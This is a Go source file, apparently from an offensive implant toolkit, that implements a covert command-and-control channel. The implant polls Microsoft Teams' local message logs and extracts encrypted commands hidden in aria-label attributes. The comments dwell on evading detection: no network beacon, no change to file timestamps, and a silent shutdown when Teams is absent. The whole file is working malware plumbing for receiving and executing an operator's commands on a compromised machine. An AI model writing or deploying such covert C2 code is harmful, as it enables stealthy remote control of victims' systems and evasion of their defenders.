package teamsc2

import (
	"bufio"
	"context"
	"os"
	"regexp"
	"sync"
	"time"
)

// DefaultPollInterval is the local-file poll cadence. 2s is far more aggressive
// than the network beacons (LoTS 30-90s) but acceptable precisely because it is
// a LOCAL file read — no network traffic, no API rate limits, no beacon
// signature. Configurable via kitgen (--teams-poll-interval).
const DefaultPollInterval = 2 * time.Second

// markerPattern extracts the encrypted command from an aria-label attribute.
//
// It matches aria-label= optionally followed by an escaped or plain quote, then
// captures a base64 run. Because the base64 std alphabet contains no '"' or
// '\', this is robust to Teams storing the HTML JSON-escaped (aria-label=\"..\")
// AND to attribute reordering, without brittle span-shape matching. False
// positives are eliminated downstream: only payloads that authenticate under
// the PSK-derived AES-256-GCM key are treated as commands. The {24,} floor is a
// cheap pre-filter (our smallest sealed command base64-encodes to ~40 chars).
var markerPattern = regexp.MustCompile(`aria-label=\\?"([A-Za-z0-9+/=]{24,})`)

// Reader polls Teams message-log files for encrypted commands. It follows each
// file from the last read offset (tail -f semantics), de-duplicates already-seen
// payloads, and decrypts under the PSK-derived key.
type Reader struct {
	psk          string
	marker       *regexp.Regexp
	pollInterval time.Duration

	// refresh re-discovers log files each poll so rotated/newly-created logs are
	// picked up automatically. Nil disables re-discovery (used in tests with a
	// fixed path set). Production wires this to resolveLogPaths.
	refresh func() ([]string, error)

	mu       sync.Mutex
	logPaths []string
	seen     map[string]bool  // processed correlation ids (dedup across polls/files)
	lastPos  map[string]int64 // read offset per file (tail-follow)
}

// NewReader resolves the host's Teams log files and builds a reader. It returns
// ErrTeamsNotFound when Teams is not installed / has cached no messages, which
// the rascal treats as "silently disable this channel".
func NewReader(psk string, pollInterval time.Duration) (*Reader, error) {
	paths, err := resolveLogPaths()
	if err != nil {
		return nil, err
	}
	r := newReader(psk, pollInterval, paths)
	r.refresh = resolveLogPaths
	return r, nil
}

// newReader is the testable constructor: it takes an explicit path set and
// leaves refresh nil.
func newReader(psk string, pollInterval time.Duration, paths []string) *Reader {
	if pollInterval <= 0 {
		pollInterval = DefaultPollInterval
	}
	return &Reader{
		psk:          psk,
		marker:       markerPattern,
		pollInterval: pollInterval,
		logPaths:     append([]string(nil), paths...),
		seen:         make(map[string]bool),
		lastPos:      make(map[string]int64),
	}
}

// Interval reports the configured poll cadence.
func (r *Reader) Interval() time.Duration { return r.pollInterval }

// Paths returns a snapshot of the log files currently tracked.
func (r *Reader) Paths() []string {
	r.mu.Lock()
	defer r.mu.Unlock()
	return append([]string(nil), r.logPaths...)
}

// Poll reads all tracked log files from their last offset and returns any new,
// successfully-decrypted commands. Unreadable files are skipped, not fatal.
func (r *Reader) Poll(ctx context.Context) ([]Command, error) {
	r.mu.Lock()
	if r.refresh != nil {
		if fresh, err := r.refresh(); err == nil {
			r.mergePathsLocked(fresh)
		}
	}
	paths := append([]string(nil), r.logPaths...)
	r.mu.Unlock()

	var commands []Command
	for _, p := range paths {
		select {
		case <-ctx.Done():
			return commands, ctx.Err()
		default:
		}
		commands = append(commands, r.tailFile(p)...)
	}
	return commands, nil
}

// Run polls on the configured interval until ctx is cancelled, invoking
// onCommand for every new decrypted command. It encapsulates the loop so the
// rascal wiring stays a one-liner.
func (r *Reader) Run(ctx context.Context, onCommand func(Command)) {
	t := time.NewTicker(r.pollInterval)
	defer t.Stop()
	for {
		select {
		case <-ctx.Done():
			return
		case <-t.C:
			cmds, _ := r.Poll(ctx)
			for _, c := range cmds {
				onCommand(c)
			}
		}
	}
}

func (r *Reader) mergePathsLocked(fresh []string) {
	known := make(map[string]struct{}, len(r.logPaths))
	for _, p := range r.logPaths {
		known[p] = struct{}{}
	}
	for _, p := range fresh {
		if _, ok := known[p]; !ok {
			r.logPaths = append(r.logPaths, p)
		}
	}
}

// tailFile reads new lines from path starting at the stored offset, extracts
// and decrypts commands, and advances the offset. It handles rotation: if the
// file is now shorter than the last offset it was truncated/rotated, so it
// re-reads from the start.
func (r *Reader) tailFile(path string) []Command {
	f, err := os.Open(path) // read-only; does not update mtime
	if err != nil {
		return nil
	}
	defer f.Close()

	r.mu.Lock()
	start := r.lastPos[path]
	r.mu.Unlock()

	if fi, err := f.Stat(); err == nil && fi.Size() < start {
		start = 0 // rotated or truncated
	}
	if start > 0 {
		if _, err := f.Seek(start, 0); err != nil {
			start = 0
		}
	}

	var commands []Command
	scanner := bufio.NewScanner(f)
	scanner.Buffer(make([]byte, 0, 64*1024), 8*1024*1024) // Teams lines can be large
	for scanner.Scan() {
		for _, m := range r.marker.FindAllStringSubmatch(scanner.Text(), -1) {
			cmd, err := DecodeCommand(m[1], r.psk)
			if err != nil {
				continue // not our command (real aria-label, wrong PSK, ...)
			}
			// Dedup on the operator's correlation id so a command that appears
			// in multiple / rotated log files is executed exactly once.
			r.mu.Lock()
			dup := r.seen[cmd.CmdID]
			if !dup {
				r.seen[cmd.CmdID] = true
			}
			r.mu.Unlock()
			if dup {
				continue
			}
			commands = append(commands, cmd)
		}
	}

	if pos, err := f.Seek(0, 1); err == nil {
		r.mu.Lock()
		r.lastPos[path] = pos
		r.mu.Unlock()
	}
	return commands
}
